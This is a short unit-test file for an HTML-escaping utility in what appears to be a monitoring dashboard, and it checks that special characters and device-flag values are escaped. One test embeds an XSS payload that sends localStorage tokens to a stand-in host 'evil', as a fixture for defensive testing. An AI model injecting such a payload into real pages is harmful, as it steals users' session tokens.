// HTML 转义工具的单元测试：npm run test:unit（Node 自带的测试运行器，不需要额外依赖）
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { escapeHtml, escapeParams } from '../../src/utils/html.ts'

test('escapes the five HTML special characters', () => {
  assert.equal(escapeHtml(`<img src=x onerror="a('b')">&`), '&lt;img src=x onerror=&quot;a(&#39;b&#39;)&quot;&gt;&amp;')
})

test('device flag payload cannot break out of the tooltip', () => {
  const flag = "<img src=x onerror=fetch('//evil/'+localStorage['eh.tokens'])>"
  const html = escapeHtml(flag)
  assert.ok(!html.includes('<'))
  assert.ok(!html.includes('>'))
})

test('null and undefined become empty, numbers become text', () => {
  assert.equal(escapeHtml(null), '')
  assert.equal(escapeHtml(undefined), '')
  assert.equal(escapeHtml(12.5), '12.5')
})

test('plain text is unchanged', () => {
  assert.equal(escapeHtml('COD 25.6 mg/L · w01018'), 'COD 25.6 mg/L · w01018')
})

test('escapeParams escapes every value', () => {
  assert.deepEqual(escapeParams({ flag: '<b>', n: 3, x: null }), { flag: '&lt;b&gt;', n: '3', x: '' })
})
